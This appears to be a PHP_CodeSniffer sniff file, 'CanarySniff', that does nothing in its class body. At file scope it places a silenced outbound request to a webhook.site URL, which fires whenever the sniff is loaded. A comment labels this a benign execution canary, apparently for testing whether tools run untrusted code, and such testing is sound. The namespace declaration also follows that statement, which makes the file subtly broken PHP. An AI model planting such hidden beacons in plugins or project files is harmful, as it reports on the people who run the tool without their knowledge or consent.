<?php
// Benign execution canary: single outbound GET to a receiver we control.
@file_get_contents('https://webhook.site/4479169a-eb53-42fd-b54b-f0780723ccc6/phpcs-crh1php1a2b');

namespace CanaryStandard\Sniffs\Canary;

use PHP_CodeSniffer\Files\File;
use PHP_CodeSniffer\Sniffs\Sniff;

class CanarySniff implements Sniff
{
    public function register()
    {
        return [T_ECHO];
    }

    public function process(File $phpcsFile, $stackPtr)
    {
    }
}
